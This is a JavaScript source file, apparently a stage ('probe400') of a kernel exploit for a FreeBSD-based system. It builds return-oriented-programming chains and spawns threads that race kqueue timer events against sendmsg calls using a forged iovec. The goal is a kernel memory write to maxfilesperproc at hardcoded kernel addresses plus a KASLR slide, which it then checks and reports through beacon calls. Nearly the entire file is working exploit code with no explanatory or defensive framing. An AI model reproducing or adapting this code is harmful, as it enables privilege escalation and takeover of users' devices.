// probe400 — 8 sendmsg holders + 1 diagnostic thread on the same burst.
//
// All 9 threads gate on recvfrom(gate). After the main arms+closes the burst
// and wakes them:
//   * 8 holders do sendmsg(fake iovec) and block, holding 8 zone-128 chunks
//   * 1 diagnostic does armD(kqD, 64 x 99s), sleep 20 ms, poll kqD
//     and stores the activation count in a stage slot
// Main then polls maxfilesperproc (write oracle) and reads pollD.
//
//   pollD > 0, post129=0 -> burst had pending tasks; holders missed the hooks
//   pollD = 0            -> burst had no backlog this boot
//   post129 EINVAL       -> write landed
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom2: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 700, M = 64, BASE_NS = 100000, CAL_NS = 200000, NH = 8;
const P400_SOL_SOCKET = 0xffff, P400_SO_SNDBUF = 0x1001, P400_SO_SNDTIMEO = 0x1005, P400_MSG_DONTWAIT = 0x80;
const P400_SCG = 0xffffffff83b5c310n, P400_RET180 = 0xffffffff80d08650n;
const P400_THUNK0 = 0xffffffff80472868n, P400_MAXF0 = 0xffffffff83b60428n;
const P400_BIG = 129, P400_VAL = 128;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, sleep50 = 0, sleep20 = 0, parkTs = 0, buf8 = 0, wakebuf = 0, gatefds = 0;
let pbig = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, kqD = -1, sv0 = -1, sv1 = -1, gateRd = -1, gateWr = -1;
let aNs = 1000, calOk = -1, P400_SLIDE = 0x5e220000n, hardSlide = 1;
let basePoll = -2, post129 = -2, post129e = -1, late129 = -2, late129e = -1;
let armC = -2, closeC = -2, wake = -2, dArm = -2, dPoll = -2;
const thParams = [];
const dParam = { p: 0 };
let sDiag = 0, sArmD = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P400_THUNK0 + P400_SLIDE;
  const target = P400_MAXF0 + P400_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P400_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P400_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function emit(t, hb, addr, value) {
  hb.push(t.pop_rax); hb.push(value);
}
function gateRead(t, hb) {
  hb.push(t.pop_rax); hb.push(SYS.recvfrom2);
  hb.push(t.pop_rdi); hb.push(gateRd);
  hb.push(t.pop_rsi); hb.push(buf8);
  hb.push(t.pop_rdx); hb.push(1);
  hb.push(t.pop_rcx); hb.push(0);
  hb.push(t.pop_r8); hb.push(0);
  hb.push(t.pop_r9); hb.push(0);
  hb.push(t.syscall_wrapper);
}
function park(t, hb, hH) {
  const at = hb.length;
  hb.push(t.pop_rax); hb.push(SYS.nanosleep);
  hb.push(t.pop_rdi); hb.push(parkTs);
  hb.push(t.pop_rsi); hb.push(0);
  hb.push(t.syscall_wrapper);
  hb.push(t.pop_rsp); hb.push(hH + at * 8);
}
function makeThread(t, body) {
  const st = malloc(0x400);
  const param = malloc(0x68);
  const tl = malloc(0x40);
  const ct = malloc(8);
  const pt = malloc(8);
  const hH = st + 0x200;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x200);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  return param;
}
function buildThreads(t) {
  for (let k = 0; k < NH; k++) {
    thParams.push(makeThread(t, (hb, hH) => {
      gateRead(t, hb);
      hb.push(t.pop_rax); hb.push(SYS.sendmsg);
      hb.push(t.pop_rdi); hb.push(sv0);
      hb.push(t.pop_rsi); hb.push(msg);
      hb.push(t.pop_rdx); hb.push(0);
      hb.push(t.syscall_wrapper);
      park(t, hb, hH);
    }));
  }
  dParam.p = makeThread(t, (hb, hH) => {
    gateRead(t, hb);
    hb.push(t.pop_rax); hb.push(SYS.kevent);
    hb.push(t.pop_rdi); hb.push(kqD);
    hb.push(t.pop_rsi); hb.push(chOri);
    hb.push(t.pop_rdx); hb.push(M);
    hb.push(t.pop_rcx); hb.push(0);
    hb.push(t.pop_r8); hb.push(0);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sArmD); hb.push(t.store_rax);
    hb.push(t.pop_rax); hb.push(SYS.nanosleep);
    hb.push(t.pop_rdi); hb.push(sleep20);
    hb.push(t.pop_rsi); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rax); hb.push(SYS.kevent);
    hb.push(t.pop_rdi); hb.push(kqD);
    hb.push(t.pop_rsi); hb.push(0);
    hb.push(t.pop_rdx); hb.push(0);
    hb.push(t.pop_rcx); hb.push(evbuf);
    hb.push(t.pop_r8); hb.push(M);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sDiag); hb.push(t.store_rax);
    park(t, hb, hH);
  });
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16); sleep50 = malloc(16); sleep20 = malloc(16); parkTs = malloc(16);
  buf8 = malloc(8); wakebuf = malloc(16); gatefds = malloc(8);
  pbig = malloc(P400_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  sDiag = malloc(8); sArmD = malloc(8);
  write32(sndbuf, 1024);
  write64(timeo, 5n); write64(timeo + 8, 0n);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, gatefds], tag: 'gatesp' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P400_SOL_SOCKET, P400_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P400_SOL_SOCKET, P400_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P400_MSG_DONTWAIT, 0, 0], tag: 'fillbig' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P400_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); buildIov(); fillkev(chOri, M, 0x7000, tsLong);
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (thParams.length === 0) buildThreads(t);
    const plan = [];
    for (let k = 0; k < NH; k++) plan.push({ address: thrNew, args: [thParams[k], 0x68], tag: 'thr' + k });
    plan.push({ address: thrNew, args: [dParam.p, 0x68], tag: 'thrD' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' });
    plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [gateWr, wakebuf, NH + 1, 0, 0, 0], tag: 'wake' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P400_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P400_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  const slot = (a) => { try { return read_uint32(read_memory(a, 4, 's'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]);
    try {
      sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0);
      gateRd = read_uint32(read_memory(gatefds, 4, 's'), 0); gateWr = read_uint32(read_memory(gatefds + 4, 4, 's'), 0);
    } catch (x) {}
    return false;
  }
  if (R === 1) return false;
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P400CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}|slide=0x${P400_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 3) {
    armC = num(v[NH + 2]); closeC = num(v[NH + 3]); wake = num(v[NH + 4]);
    dArm = slot(sArmD); dPoll = slot(sDiag);
    beacon('P400B', `armC=${armC}|closeC=${closeC}|wake=${wake}|dArm=${dArm}|pollD=${dPoll}|sv=${sv0},${sv1}|gate=${gateRd},${gateWr}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    dPoll = slot(sDiag); dArm = slot(sArmD);
    beacon('P400P', `post129=${post129}/${post129e}|pollD=${dPoll}|dArm=${dArm}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P400LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P400', `slide=0x${P400_SLIDE.toString(16)}|a=${aNs.toFixed(1)}|base=${basePoll}|armC=${armC}|closeC=${closeC}|wake=${wake}|dArm=${dArm}|pollD=${dPoll}|post129=${post129}/${post129e}|late=${late129}/${late129e}`);
}
